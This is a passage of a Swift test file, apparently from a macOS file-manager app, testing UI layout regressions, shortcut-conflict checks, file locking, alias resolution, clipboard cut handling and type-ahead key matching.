        pathBar.layoutSubtreeIfNeeded()
        let scrollContainer = pathBar.subviews.first { $0.clipsToBounds }
        #expect(scrollContainer != nil)
        let visibleSegments = (scrollContainer?.subviews ?? []).filter { !$0.isHidden }
        #expect(!visibleSegments.isEmpty)
        for seg in visibleSegments {
            #expect(seg.frame.maxX <= (scrollContainer?.bounds.width ?? 180) + 0.5)
        }
        #expect(pathBar.visibleSegmentTitles.last == "Gotoo")

        let prevShowBrief = AppState.shared.settings.ai.showFolderBrief
        AppState.shared.updateSettings { $0.ai.showFolderBrief = true }
        defer { AppState.shared.updateSettings { $0.ai.showFolderBrief = prevShowBrief } }

        let browser = FileBrowserView(frame: NSRect(x: 0, y: 0, width: 600, height: 400))
        browser.showMode(.list, pushEntries: false)
        browser.setMultiPane(false)
        browser.setActivePane(true)
        browser.layoutSubtreeIfNeeded()
        #expect(browser.listView.frame.height == 400)

        browser.setMultiPane(true)
        browser.layoutSubtreeIfNeeded()
        #expect(browser.listView.frame.height == 400)

        browser.setMultiPane(false)
        browser.showMode(.spatial, pushEntries: false)
        browser.layoutSubtreeIfNeeded()
        #expect(browser.spatialView.frame.height == 400)

        browser.showMode(.list, pushEntries: false)
        browser.frame.size.width = 400
        browser.layoutSubtreeIfNeeded()
        #expect(browser.listView.frame.height == 400)

        let stash = StashShelfView(frame: NSRect(x: 0, y: 0, width: 460, height: 44))
        stash.layoutSubtreeIfNeeded()
        let card = stash.subviews.first
        let visiblePills = (card?.subviews ?? [])
            .compactMap { $0 as? GotooPillButton }
            .filter { !$0.isHidden }
            .sorted { $0.frame.minX < $1.frame.minX }
        #expect(visiblePills.count == 3)
        for idx in 0..<(visiblePills.count - 1) {
            #expect(visiblePills[idx].frame.maxX <= visiblePills[idx + 1].frame.minX + 0.5)
        }
    }

    @MainActor
    @Test("Wave 2 UI regressions: card canvas surface, CloudDrive compact height, Preferences clarity, and inline host+port")
    func wave2UIPolishRegressions() {
        func findViews<T: NSView>(in root: NSView?, as type: T.Type = T.self) -> [T] {
            guard let root else { return [] }
            var found: [T] = []
            if let match = root as? T { found.append(match) }
            for sub in root.subviews { found.append(contentsOf: findViews(in: sub, as: type)) }
            return found
        }

        let theme = AppState.shared.resolvedTheme
        let card = GotooCardView(frame: NSRect(x: 0, y: 0, width: 200, height: 100))
        #expect(card.useSheetCanvasSurface == false)
        #expect(card.contentContainer.layer?.backgroundColor == theme.surfaceRaised.cgColor)
        card.useSheetCanvasSurface = true
        #expect(card.contentContainer.layer?.backgroundColor == theme.surfaceBackground.cgColor)

        let cloudWC = CloudDriveWindowController()
        cloudWC.applyDockedFrame(NSRect(x: 100, y: 100, width: 540, height: 800))
        #expect((cloudWC.window?.frame.height ?? 999) <= 460)

        let prefsWC = PreferencesWindowController()
        let prefsCards: [GotooCardView] = findViews(in: prefsWC.window?.contentView)
        #expect(prefsCards.contains { $0.useSheetCanvasSurface })
        prefsWC.selectPage(.themes)
        prefsWC.selectPage(.locations)
        prefsWC.selectPage(.ai)
        let aiPopups: [GotooPopUpButton] = findViews(in: prefsWC.window?.contentView)
        #expect(aiPopups.contains { $0.items.contains(GotooL10n.text("prefs.ai.engineOption.auto", defaultValue: "Auto Route (Apple → Local → Rules)")) })
        prefsWC.selectPage(.shortcuts)

        let serverWC = ConnectServerWindowController()
        let fields: [GotooCapsuleTextField] = findViews(in: serverWC.window?.contentView)
        let hostField = fields.first { $0.placeholderString == "files.example.com" }
        let portField = fields.first { $0.stringValue == "443" }
        #expect(hostField != nil && portField != nil)
        if let h = hostField, let p = portField {
            #expect(abs(h.frame.minY - p.frame.minY) < 1.0)
        }
    }

    @MainActor
    @Test("Wave 3 UI regressions: FolderSync compact width, BatchRename preset button, FileInfo clarity, Dedupe thumbnails")
    func wave3ToolWindowsRegressions() throws {
        func findViews<T: NSView>(in root: NSView?, as type: T.Type = T.self) -> [T] {
            guard let root else { return [] }
            var found: [T] = []
            if let match = root as? T { found.append(match) }
            for sub in root.subviews { found.append(contentsOf: findViews(in: sub, as: type)) }
            return found
        }

        let dir = try makeTempDir()
        defer { try? FileManager.default.removeItem(at: dir) }

        let deepLeft = dir.appendingPathComponent("VeryLongFolderNameOne/SubFolderAlpha/WorkspaceLeft", isDirectory: true)
        let deepRight = dir.appendingPathComponent("VeryLongFolderNameTwo/SubFolderBeta/WorkspaceRight", isDirectory: true)
        try FileManager.default.createDirectory(at: deepLeft, withIntermediateDirectories: true)
        try FileManager.default.createDirectory(at: deepRight, withIntermediateDirectories: true)

        let syncWC = FolderSyncWindowController(leftURL: deepLeft, rightURL: deepRight)
        syncWC.window?.contentView?.layoutSubtreeIfNeeded()
        #expect((syncWC.window?.frame.width ?? 9999) <= 960)

        let smallURL = dir.appendingPathComponent("README.md")
        try Data(repeating: 0x41, count: 679).write(to: smallURL)
        let smallEntry = FileService.makeEntry(for: smallURL)

        let renameWC = BatchRenameWindowController(entries: [smallEntry])
        if RenamePresetStore.loadAll().isEmpty {
            let btns: [GotooPillButton] = findViews(in: renameWC.window?.contentView)
            let expectedDeleteTitle = GotooL10n.text("batchRename.button.deletePreset", defaultValue: "Delete Preset", comment: "")
            let delPresetBtn = btns.first { $0.title == expectedDeleteTitle }
            #expect(delPresetBtn?.isEnabled == false)
        }

        let infoWC = FileInfoWindowController(entry: smallEntry)
        let infoLabels: [NSTextField] = findViews(in: infoWC.window?.contentView)
        #expect(!infoLabels.contains { $0.stringValue == "尺寸" })
        #expect(!infoLabels.contains { $0.stringValue.contains("679 字节") })
        #expect(infoLabels.contains { $0.stringValue == "679 B" })

        let dedupeItemA = DuplicateGroup.Item(
            url: smallURL, sizeBytes: 679, pixelWidth: 800, pixelHeight: 600, similarity: 1.0, isRecommendedKeeper: true, selectedForTrash: false)
        let dedupeItemB = DuplicateGroup.Item(
            url: smallURL, sizeBytes: 679, pixelWidth: 800, pixelHeight: 600, similarity: 0.94, isRecommendedKeeper: false, selectedForTrash: true)
        let dedupeGroup = DuplicateGroup(kind: .visualSimilar, title: "截图对比", items: [dedupeItemA, dedupeItemB])
        let dedupeWC = DedupeStudioWindowController(directory: dir, precomputedGroups: [dedupeGroup], embedded: true)
        dedupeWC.rootView.frame = NSRect(x: 0, y: 0, width: 720, height: 260)
        dedupeWC.rootView.layoutSubtreeIfNeeded()
        let dedupeButtons: [GotooPillButton] = findViews(in: dedupeWC.embeddedHeaderAccessoryView)
        #expect(dedupeButtons.contains { $0.title == "清理" || $0.title == "清理 1" })
        let dedupeTables: [NSTableView] = findViews(in: dedupeWC.rootView)
        if let tbl = dedupeTables.first, let rowView = tbl.view(atColumn: 0, row: 1, makeIfNecessary: true) {
            let imgs: [NSImageView] = findViews(in: rowView)
            #expect(!imgs.isEmpty)
        } else {
            Issue.record("Expected DedupeItemCell at row 1")
        }

        let timelineDB = try SQLiteDatabase(url: dir.appendingPathComponent("timeline.sqlite"))
        let timelineWC = TransactionTimelineWindowController(journal: TransactionJournal(database: timelineDB), embedded: true)
        let timelineTables: [NSTableView] = findViews(in: timelineWC.rootView)
        #expect(timelineTables.count == 2)
        for tbl in timelineTables {
            #expect(tbl.style == .plain)
            #expect(tbl.intercellSpacing == .zero)
        }
    }

    // MARK: - 14. Fundamental File Manager Capabilities Coverage

    @MainActor
    @Test("ShortcutRegistry guarantees zero conflicts across all presets and NSMenu items")
    func shortcutRegistryAllDefaultsHaveZeroConflicts() {
        let forbiddenLookUp = KeyBinding(key: "d", modifiers: [.control, .command])
        for preset in ShortcutPreset.allCases {
            for action in ShortcutActionID.allCases {
                let binding = ShortcutRegistry.defaultBinding(for: action, preset: preset)
                #expect(!binding.keyEquivalent.isEmpty, "Missing default binding for \(action.rawValue) in \(preset.rawValue)")
                #expect(binding != forbiddenLookUp, "Action \(action.rawValue) in \(preset.rawValue) collides with macOS Look Up (⌃⌘D)")
                let conflict = ShortcutRegistry.findConflict(for: binding, excluding: action, preset: preset, custom: [:])
                #expect(conflict == nil, "Default binding conflict in \(preset.rawValue) between \(action.rawValue) and \(conflict?.rawValue ?? "")")
            }
        }

        let prevPreset = AppState.shared.settings.shortcutPreset
        let prevCustom = AppState.shared.settings.customShortcuts
        defer {
            AppState.shared.updateSettings {
                $0.shortcutPreset = prevPreset
                $0.customShortcuts = prevCustom
            }
        }

        func collectMenuBindings(in menu: NSMenu, prefix: String = "") -> [(path: String, key: String, mods: UInt)] {
            var results: [(path: String, key: String, mods: UInt)] = []
            for item in menu.items {
                let itemPath = prefix.isEmpty ? item.title : "\(prefix) > \(item.title)"
                if !item.keyEquivalent.isEmpty {
                    let allowed: NSEvent.ModifierFlags = [.command, .option, .control, .shift]
                    let normalizedMods = item.keyEquivalentModifierMask.intersection(allowed).rawValue
                    results.append((itemPath, item.keyEquivalent.lowercased(), normalizedMods))
                }
                if let sub = item.submenu {
                    results.append(contentsOf: collectMenuBindings(in: sub, prefix: itemPath))
                }
            }
            return results
        }

        let delegate = AppDelegate()
        for preset in ShortcutPreset.allCases {
            AppState.shared.updateSettings {
                $0.shortcutPreset = preset
                $0.customShortcuts.removeAll()
            }
            let mainMenu = delegate.buildMainMenuForTesting()
            let allBindings = collectMenuBindings(in: mainMenu)
            var seen: [String: String] = [:]
            for entry in allBindings {
                let sig = "\(entry.key)|\(entry.mods)"
                if let existing = seen[sig] {
                    Issue.record("Duplicate menu shortcut in \(preset.rawValue): \(existing) vs \(entry.path) (\(sig))")
                } else {
                    seen[sig] = entry.path
                }
            }
        }
    }

    @MainActor
    @Test("UserSettings decodes missing shortcutPreset to gotooDefault and setShortcutPreset updates live menu bindings")
    func shortcutPresetDecodingAndLiveMenuUpdates() throws {
        // 1. Legacy settings.json without shortcutPreset decodes cleanly to .gotooDefault
        let legacyJSON = Data("{\"showHiddenFiles\":true}".utf8)
        let decoded = try JSONDecoder().decode(UserSettings.self, from: legacyJSON)
        #expect(decoded.shortcutPreset == .gotooDefault)
        #expect(decoded.showHiddenFiles == true)

        let prevPreset = AppState.shared.settings.shortcutPreset
        let prevCustom = AppState.shared.settings.customShortcuts
        defer {
            AppState.shared.updateSettings {
                $0.shortcutPreset = prevPreset
                $0.customShortcuts = prevCustom
            }
        }

        // 2. Preserve non-conflicting custom override and clear conflicting override when switching preset
        AppState.shared.updateSettings {
            $0.shortcutPreset = .gotooDefault
            $0.customShortcuts = [:]
        }
        let nonConflictingCustom = KeyBinding(key: "j", modifiers: [.command, .option, .shift])
        let conflictingWithFinderDuplicate = KeyBinding(key: "d", modifiers: [.command])
        AppState.shared.setShortcut(nonConflictingCustom, for: .refresh)
        AppState.shared.setShortcut(conflictingWithFinderDuplicate, for: .goHome, clearConflictingAction: .cycleLayout)

        let delegate = AppDelegate()
        let mainMenu = delegate.buildMainMenuForTesting()

        AppState.shared.setShortcutPreset(.finderCompatible)
        #expect(AppState.shared.settings.shortcutPreset == .finderCompatible)
        #expect(AppState.shared.binding(for: .refresh) == nonConflictingCustom)
        #expect(AppState.shared.binding(for: .duplicate) == KeyBinding(key: "d", modifiers: [.command]))
        #expect(AppState.shared.binding(for: .goDesktop) == KeyBinding(key: "d", modifiers: [.command, .shift]))
        #expect(AppState.shared.binding(for: .connectServer) == KeyBinding(key: "k", modifiers: [.command, .shift]))
        #expect(AppState.shared.binding(for: .cycleLayout) == KeyBinding(key: "b", modifiers: [.command, .option]))
        #expect(AppState.shared.binding(for: .toggleDarkMode) == KeyBinding(key: "d", modifiers: [.command, .option, .shift]))
        #expect(AppState.shared.binding(for: .goHome) == ShortcutRegistry.defaultBinding(for: .goHome, preset: .finderCompatible))

        // 3. Live menu update via applyShortcuts reflects Finder bindings
        delegate.applyShortcuts(from: AppState.shared.settings)

        func findMenuItem(in menu: NSMenu, action: Selector) -> NSMenuItem? {
            for item in menu.items {
                if item.action == action { return item }
                if let sub = item.submenu, let hit = findMenuItem(in: sub, action: action) {
                    return hit
                }
            }
            return nil
        }

        let dupItem = findMenuItem(in: mainMenu, action: NSSelectorFromString("duplicateSelected"))
        let desktopItem = findMenuItem(in: mainMenu, action: NSSelectorFromString("goDesktop"))
        let connectItem = findMenuItem(in: mainMenu, action: NSSelectorFromString("connectServer"))
        #expect(dupItem?.keyEquivalent == "d")
        #expect(dupItem?.keyEquivalentModifierMask == [.command])
        #expect(desktopItem?.keyEquivalent == "d")
        #expect(desktopItem?.keyEquivalentModifierMask == [.command, .shift])
        #expect(connectItem?.keyEquivalent == "k")
        #expect(connectItem?.keyEquivalentModifierMask == [.command, .shift])
    }

    @Test("FileService resolves symlink and Finder alias originals, locks files, and empties trash directory")
    func fileServiceOriginalLockAndEmptyTrash() throws {
        let dir = try makeTempDir()
        defer { try? FileManager.default.removeItem(at: dir) }

        let targetURL = dir.appendingPathComponent("original.txt")
        try Data("hello".utf8).write(to: targetURL)

        let symlinkURL = dir.appendingPathComponent("link-to-original.txt")
        try FileManager.default.createSymbolicLink(at: symlinkURL, withDestinationURL: targetURL)
        let resolvedSym = FileService.resolveOriginalURL(for: symlinkURL)
        #expect(resolvedSym?.standardizedFileURL.path == targetURL.standardizedFileURL.path)

        let aliasEntry = FileService.makeEntry(for: targetURL)
        if case .success(let aliasURL) = FileService.makeAlias(aliasEntry) {
            #expect(FileService.isAliasFile(at: aliasURL) == true)
            let resolvedAlias = FileService.resolveOriginalURL(for: aliasURL)
            #expect(resolvedAlias?.standardizedFileURL.path == targetURL.standardizedFileURL.path)
        }

        #expect(FileService.isLocked(at: targetURL) == false)
        if case .failure(let err) = FileService.setLocked(true, for: [targetURL]) {
            Issue.record("Failed to lock file: \(err.message)")
        }
        #expect(FileService.isLocked(at: targetURL) == true)
        if case .failure(let err) = FileService.setLocked(false, for: [targetURL]) {
            Issue.record("Failed to unlock file: \(err.message)")
        }
        #expect(FileService.isLocked(at: targetURL) == false)

        let mockTrash = dir.appendingPathComponent("MockTrash", isDirectory: true)
        try FileManager.default.createDirectory(at: mockTrash, withIntermediateDirectories: true)
        try Data("a".utf8).write(to: mockTrash.appendingPathComponent("junk1.txt"))
        try FileManager.default.createDirectory(at: mockTrash.appendingPathComponent("junkFolder", isDirectory: true), withIntermediateDirectories: true)
        #expect(FileService.trashContents(in: mockTrash).count == 2)
        switch FileService.emptyTrash(in: mockTrash) {
        case .success(let removed):
            #expect(removed == 2)
        case .failure(let err):
            Issue.record("emptyTrash failed: \(err.message)")
        }
        #expect(FileService.trashContents(in: mockTrash).isEmpty)
    }

    @MainActor
    @Test("ClipboardService exposes activeCutPaths for cut mode and clears on cancelCut")
    func clipboardCutVisualPathsAndCancel() throws {
        let dir = try makeTempDir()
        defer { try? FileManager.default.removeItem(at: dir) }

        let a = dir.appendingPathComponent("cut-a.txt")
        let b = dir.appendingPathComponent("cut-b.txt")
        try Data("a".utf8).write(to: a)
        try Data("b".utf8).write(to: b)

        let clip = ClipboardService()
        var changeEvents = 0
        clip.onChange = { changeEvents += 1 }

        clip.cut([a, b])
        #expect(clip.mode == .cut)
        #expect(clip.activeCutPaths == Set([a.standardizedFileURL.path, b.standardizedFileURL.path]))
        #expect(changeEvents == 1)

        clip.copy([a])
        #expect(clip.mode == .copy)
        #expect(clip.activeCutPaths.isEmpty)
        #expect(changeEvents == 2)

        clip.cut([b])
        #expect(clip.activeCutPaths == Set([b.standardizedFileURL.path]))
        let cancelled = clip.cancelCut()
        #expect(cancelled == true)
        #expect(clip.activeCutPaths.isEmpty)
        #expect(clip.hasItems == false)
        #expect(changeEvents == 4)
        #expect(clip.cancelCut() == false)
    }

    @MainActor
    @Test("FileInfoWindowController supports single-item lock toggle and multi-item summary mode")
    func fileInfoMultiItemAndLocking() async throws {
        let dir = try makeTempDir()
        defer { try? FileManager.default.removeItem(at: dir) }

        let f1 = dir.appendingPathComponent("one.txt")
        let f2 = dir.appendingPathComponent("two.txt")
        try Data(repeating: 0x58, count: 120).write(to: f1)
        try Data(repeating: 0x59, count: 280).write(to: f2)
        defer { _ = FileService.setLocked(false, for: [f1, f2]) }

        let e1 = FileService.makeEntry(for: f1)
        let e2 = FileService.makeEntry(for: f2)

        let singleInfo = FileInfoWindowController(entry: e1)
        defer { singleInfo.close() }
        await singleInfo.waitForPendingOperationsForTesting()
        #expect(singleInfo.isMultiSelectionMode == false)
        #expect(singleInfo.entryCount == 1)
        #expect(singleInfo.isLockedChecked == false)

        if case .success = FileService.setLocked(true, for: [f1]) {
            let lockedInfo = FileInfoWindowController(entry: FileService.makeEntry(for: f1))
            defer { lockedInfo.close() }
            await lockedInfo.waitForPendingOperationsForTesting()
            #expect(lockedInfo.isLockedChecked == true)
        }
        _ = FileService.setLocked(false, for: [f1])

        let multiInfo = FileInfoWindowController(entries: [e1, e2])
        defer { multiInfo.close() }
        #expect(multiInfo.isMultiSelectionMode == true)
        #expect(multiInfo.entryCount == 2)
        #expect(multiInfo.window?.title == "多项简介（2 个项目）")
        #expect(multiInfo.displayedSizeText.contains("400"))
    }

    @MainActor
    @Test("TypeAheadMatcher handles prefix jump, repeated single-key cycle, modifier ignore, and timeout reset")
    func typeAheadMatcherPrefixCycleAndReset() {
        let entries = ["alpha.txt", "apricot.txt", "avocado.txt", "beta.txt"].map { (itemName: String) in
            FileEntry(url: URL(fileURLWithPath: "/tmp/\(itemName)"), name: itemName, isDirectory: false)
        }
        let matcher = TypeAheadMatcher(resetInterval: 0.9)
        let t0 = Date(timeIntervalSince1970: 1000)

        #expect(matcher.feed(character: "a", entries: entries, currentIndex: nil, now: t0) == 0)
        // Repeating single char cycles from index 0 -> 1 -> 2 -> 0
        #expect(matcher.feed(character: "a", entries: entries, currentIndex: 0, now: t0.addingTimeInterval(0.2)) == 1)
        #expect(matcher.feed(character: "a", entries: entries, currentIndex: 1, now: t0.addingTimeInterval(0.3)) == 2)

        // Reset then narrow prefix "ap"
        matcher.reset()
        #expect(matcher.feed(character: "a", entries: entries, currentIndex: nil, now: t0) == 0)
        #expect(matcher.feed(character: "p", entries: entries, currentIndex: 0, now: t0.addingTimeInterval(0.1)) == 1)

        // Timeout > 0.9s clears buffer so "b" matches "beta.txt" directly
        #expect(matcher.feed(character: "b", entries: entries, currentIndex: 1, now: t0.addingTimeInterval(1.5)) == 3)

        // Command-modified key event is ignored
        if let cmdEvent = NSEvent.keyEvent(
            with: .keyDown,
            location: .zero,
            modifierFlags: [.command],
            timestamp: 0,
            windowNumber: 0,
            context: nil,
            characters: "a",
            charactersIgnoringModifiers: "a",
            isARepeat: false,
            keyCode: 0
        ) {
            #expect(matcher.feed(event: cmdEvent, entries: entries, currentIndex: nil) == nil)
        }
    }

    @MainActor
    @Test("TypeAheadMatcher.extractCharacter filters modifiers and non-printable keys")
    func typeAheadMatcherExtractCharacterFiltering() throws {
        func makeKeyEvent(
            _ characters: String,
            modifiers: NSEvent.ModifierFlags = [],
            keyCode: UInt16 = 0
        ) throws -> NSEvent {
            try #require(
                NSEvent.keyEvent(
                    with: .keyDown,
                    location: .zero,
                    modifierFlags: modifiers,
                    timestamp: 0,
                    windowNumber: 0,
                    context: nil,
                    characters: characters,
                    charactersIgnoringModifiers: characters,
                    isARepeat: false,
                    keyCode: keyCode
                )
            )
        }

        // Accepted single printable characters (no modifiers, Shift, CapsLock)
        #expect(try TypeAheadMatcher.extractCharacter(from: makeKeyEvent("a")) == "a")
        #expect(try TypeAheadMatcher.extractCharacter(from: makeKeyEvent("A", modifiers: [.shift])) == "A")
        #expect(try TypeAheadMatcher.extractCharacter(from: makeKeyEvent("z", modifiers: [.capsLock])) == "z")
        #expect(try TypeAheadMatcher.extractCharacter(from: makeKeyEvent("M", modifiers: [.shift, .capsLock])) == "M")
        #expect(try TypeAheadMatcher.extractCharacter(from: makeKeyEvent("7")) == "7")
        #expect(try TypeAheadMatcher.extractCharacter(from: makeKeyEvent(".")) == ".")
        #expect(try TypeAheadMatcher.extractCharacter(from: makeKeyEvent("_")) == "_")
        #expect(try TypeAheadMatcher.extractCharacter(from: makeKeyEvent("-")) == "-")

        // Rejected modifier combinations
        #expect(try TypeAheadMatcher.extractCharacter(from: makeKeyEvent("a", modifiers: [.command])) == nil)
        #expect(try TypeAheadMatcher.extractCharacter(from: makeKeyEvent("a", modifiers: [.option])) == nil)
        #expect(try TypeAheadMatcher.extractCharacter(from: makeKeyEvent("a", modifiers: [.control])) == nil)
        #expect(try TypeAheadMatcher.extractCharacter(from: makeKeyEvent("a", modifiers: [.command, .shift])) == nil)

        // Rejected non-printable, navigation, multi-character, and disallowed symbol events
        #expect(try TypeAheadMatcher.extractCharacter(from: makeKeyEvent("\u{F701}", keyCode: 125)) == nil)
        #expect(try TypeAheadMatcher.extractCharacter(from: makeKeyEvent("\u{F701}", modifiers: [.shift], keyCode: 125)) == nil)
        #expect(try TypeAheadMatcher.extractCharacter(from: makeKeyEvent("", keyCode: 126)) == nil)
        #expect(try TypeAheadMatcher.extractCharacter(from: makeKeyEvent(" ", keyCode: 49)) == nil)
        #expect(try TypeAheadMatcher.extractCharacter(from: makeKeyEvent("\r", keyCode: 36)) == nil)
        #expect(try TypeAheadMatcher.extractCharacter(from: makeKeyEvent("\u{1B}", keyCode: 53)) == nil)
        #expect(try TypeAheadMatcher.extractCharacter(from: makeKeyEvent("ab")) == nil)
        #expect(try TypeAheadMatcher.extractCharacter(from: makeKeyEvent("/", keyCode: 44)) == nil)
        #expect(try TypeAheadMatcher.extractCharacter(from: makeKeyEvent("!")) == nil)

        // feed(event:entries:currentIndex:) delegates to extractCharacter(from:)
        let entries = ["alpha.txt", "beta.txt"].map { itemName in
            FileEntry(url: URL(fileURLWithPath: "/tmp/\(itemName)"), name: itemName, isDirectory: false)
        }
        let matcher = TypeAheadMatcher(resetInterval: 0.9)
        #expect(try matcher.feed(event: makeKeyEvent("\u{F701}", keyCode: 125), entries: entries, currentIndex: nil) == nil)
        #expect(try matcher.feed(event: makeKeyEvent("B", modifiers: [.shift]), entries: entries, currentIndex: nil) == 1)
    }

    @MainActor
    @Test("FileListView, FileColumnsView, and FileIconsView handle grouped and ungrouped type-ahead and gate non-printable keys")
    func typeAheadSelectionAcrossViewsGroupedAndUngrouped() throws {
        _ = NSApplication.shared

        func makeKeyEvent(
            _ characters: String,
            modifiers: NSEvent.ModifierFlags = [],
            keyCode: UInt16 = 0
        ) throws -> NSEvent {
            try #require(
                NSEvent.keyEvent(
                    with: .keyDown,
                    location: .zero,
                    modifierFlags: modifiers,
                    timestamp: 0,
                    windowNumber: 0,
                    context: nil,
                    characters: characters,
                    charactersIgnoringModifiers: characters,
                    isARepeat: false,
                    keyCode: keyCode
                )
            )
        }

        let entries: [FileEntry] = [
            FileEntry(url: URL(fileURLWithPath: "/tmp/Docs"), name: "Docs", isDirectory: true),
            FileEntry(url: URL(fileURLWithPath: "/tmp/alpha.txt"), name: "alpha.txt", isDirectory: false),
            FileEntry(url: URL(fileURLWithPath: "/tmp/beta.md"), name: "beta.md", isDirectory: false),
            FileEntry(url: URL(fileURLWithPath: "/tmp/bravo.md"), name: "bravo.md", isDirectory: false),
            FileEntry(url: URL(fileURLWithPath: "/tmp/zeta.txt"), name: "zeta.txt", isDirectory: false),
        ]

        let downArrow = try makeKeyEvent("\u{F701}", keyCode: 125)
        let shiftDownArrow = try makeKeyEvent("\u{F701}", modifiers: [.shift], keyCode: 125)
        let keyB = try makeKeyEvent("b", keyCode: 11)
        let keyZ = try makeKeyEvent("z", keyCode: 6)
        let keyA = try makeKeyEvent("a", keyCode: 0)

        // 1. FileListView (ungrouped, grouped, and empty)
        let listUngrouped = FileListView(frame: NSRect(x: 0, y: 0, width: 620, height: 320))
        listUngrouped.setEntries(entries, sortKey: .name, ascending: true, groupBy: .none, folderPlacement: .top)
        #expect(listUngrouped.handleKeyEventForTesting(downArrow) == false)
        #expect(listUngrouped.handleKeyEventForTesting(shiftDownArrow) == false)
        #expect(listUngrouped.selectedEntries.isEmpty)
        #expect(listUngrouped.handleKeyEventForTesting(keyB) == true)
        #expect(listUngrouped.selectedEntries.map(\.name) == ["beta.md"])
        #expect(listUngrouped.handleKeyEventForTesting(keyB) == true)
        #expect(listUngrouped.selectedEntries.map(\.name) == ["bravo.md"])

        let listGrouped = FileListView(frame: NSRect(x: 0, y: 0, width: 620, height: 320))
        listGrouped.setEntries(entries, sortKey: .name, ascending: true, groupBy: .fileExtension, folderPlacement: .top)
        #expect(listGrouped.visibleGroupTitles.count == 3)
        #expect(listGrouped.handleKeyEventForTesting(downArrow) == false)
        #expect(listGrouped.handleKeyEventForTesting(keyB) == true)
        #expect(listGrouped.selectedEntries.map(\.name) == ["beta.md"])
        #expect(listGrouped.handleKeyEventForTesting(keyB) == true)
        #expect(listGrouped.selectedEntries.map(\.name) == ["bravo.md"])

        let listGroupedLast = FileListView(frame: NSRect(x: 0, y: 0, width: 620, height: 320))
        listGroupedLast.setEntries(entries, sortKey: .name, ascending: true, groupBy: .fileExtension, folderPlacement: .top)
        #expect(listGroupedLast.handleKeyEventForTesting(keyZ) == true)
        #expect(listGroupedLast.selectedEntries.map(\.name) == ["zeta.txt"])

        let listEmpty = FileListView(frame: NSRect(x: 0, y: 0, width: 620, height: 320))
        listEmpty.setEntries([], sortKey: .name, ascending: true, groupBy: .none, folderPlacement: .top)
        #expect(listEmpty.handleKeyEventForTesting(keyA) == false)
        #expect(listEmpty.selectedEntries.isEmpty)

        // 2. FileColumnsView (ungrouped, grouped, and empty)
        let colsUngrouped = FileColumnsView(frame: NSRect(x: 0, y: 0, width: 620, height: 320))
        colsUngrouped.setEntries(entries, sortKey: .name, ascending: true, groupBy: .none, folderPlacement: .top)
        #expect(colsUngrouped.handleKeyEventForTesting(downArrow) == false)
        #expect(colsUngrouped.handleKeyEventForTesting(shiftDownArrow) == false)
        #expect(colsUngrouped.selectedEntries.isEmpty)
        #expect(colsUngrouped.handleKeyEventForTesting(keyB) == true)
        #expect(colsUngrouped.selectedEntries.map(\.name) == ["beta.md"])
        #expect(colsUngrouped.handleKeyEventForTesting(keyB) == true)
        #expect(colsUngrouped.selectedEntries.map(\.name) == ["bravo.md"])

        let colsGrouped = FileColumnsView(frame: NSRect(x: 0, y: 0, width: 620, height: 320))
        colsGrouped.setEntries(entries, sortKey: .name, ascending: true, groupBy: .fileExtension, folderPlacement: .top)
        #expect(colsGrouped.columnGroupTitles.first?.count == 3)
        #expect(colsGrouped.handleKeyEventForTesting(downArrow) == false)
        #expect(colsGrouped.handleKeyEventForTesting(keyB) == true)
        #expect(colsGrouped.selectedEntries.map(\.name) == ["beta.md"])
        #expect(colsGrouped.handleKeyEventForTesting(keyB) == true)
        #expect(colsGrouped.selectedEntries.map(\.name) == ["bravo.md"])

        let colsGroupedLast = FileColumnsView(frame: NSRect(x: 0, y: 0, width: 620, height: 320))
        colsGroupedLast.setEntries(entries, sortKey: .name, ascending: true, groupBy: .fileExtension, folderPlacement: .top)
        #expect(colsGroupedLast.handleKeyEventForTesting(keyZ) == true)
        #expect(colsGroupedLast.selectedEntries.map(\.name) == ["zeta.txt"])

        let colsEmpty = FileColumnsView(frame: NSRect(x: 0, y: 0, width: 620, height: 320))
        colsEmpty.setEntries([], sortKey: .name, ascending: true, groupBy: .none, folderPlacement: .top)
        #expect(colsEmpty.handleKeyEventForTesting(keyA) == false)
        #expect(colsEmpty.selectedEntries.isEmpty)

        // 3. FileIconsView (ungrouped, grouped, and empty)
        let iconsUngrouped = FileIconsView(frame: NSRect(x: 0, y: 0, width: 620, height: 320))
        iconsUngrouped.setEntries(entries, sortKey: .name, ascending: true, groupBy: .none, folderPlacement: .top)
        #expect(iconsUngrouped.handleKeyEventForTesting(downArrow) == false)
        #expect(iconsUngrouped.handleKeyEventForTesting(shiftDownArrow) == false)
        #expect(iconsUngrouped.selectedEntries.isEmpty)
        #expect(iconsUngrouped.handleKeyEventForTesting(keyB) == true)
        #expect(iconsUngrouped.selectedEntries.map(\.name) == ["beta.md"])
        #expect(iconsUngrouped.handleKeyEventForTesting(keyB) == true)
        #expect(iconsUngrouped.selectedEntries.map(\.name) == ["bravo.md"])

        let iconsGrouped = FileIconsView(frame: NSRect(x: 0, y: 0, width: 620, height: 320))
        iconsGrouped.setEntries(entries, sortKey: .name, ascending: true, groupBy: .fileExtension, folderPlacement: .top)
        #expect(iconsGrouped.visibleGroupTitles.count == 3)
        #expect(iconsGrouped.handleKeyEventForTesting(downArrow) == false)
        #expect(iconsGrouped.handleKeyEventForTesting(keyB) == true)
        #expect(iconsGrouped.selectedEntries.map(\.name) == ["beta.md"])
        #expect(iconsGrouped.handleKeyEventForTesting(keyB) == true)
        #expect(iconsGrouped.selectedEntries.map(\.name) == ["bravo.md"])

        let iconsGroupedLast = FileIconsView(frame: NSRect(x: 0, y: 0, width: 620, height: 320))
        iconsGroupedLast.setEntries(entries, sortKey: .name, ascending: true, groupBy: .fileExtension, folderPlacement: .top)
        #expect(iconsGroupedLast.handleKeyEventForTesting(keyZ) == true)
        #expect(iconsGroupedLast.selectedEntries.map(\.name) == ["zeta.txt"])

        let iconsEmpty = FileIconsView(frame: NSRect(x: 0, y: 0, width: 620, height: 320))
        iconsEmpty.setEntries([], sortKey: .name, ascending: true, groupBy: .none, folderPlacement: .top)
        #expect(iconsEmpty.handleKeyEventForTesting(keyA) == false)
        #expect(iconsEmpty.selectedEntries.isEmpty)
    }

    @MainActor
    @Test("Type-ahead early gating benchmark over 500 arrow keypresses on 5,000 entries")
    func typeAheadEarlyGatingBenchmark500ArrowsOn5000Entries() throws {
        _ = NSApplication.shared

        var entries: [FileEntry] = []
        entries.reserveCapacity(5_000)
        for idx in 0..<5_000 {
            let name = String(format: "item_%04d.txt", idx)
            entries.append(FileEntry(url: URL(fileURLWithPath: "/tmp/\(name)"), name: name, isDirectory: false))
        }

        let downArrow = try #require(
            NSEvent.keyEvent(
                with: .keyDown,
                location: .zero,
                modifierFlags: [],
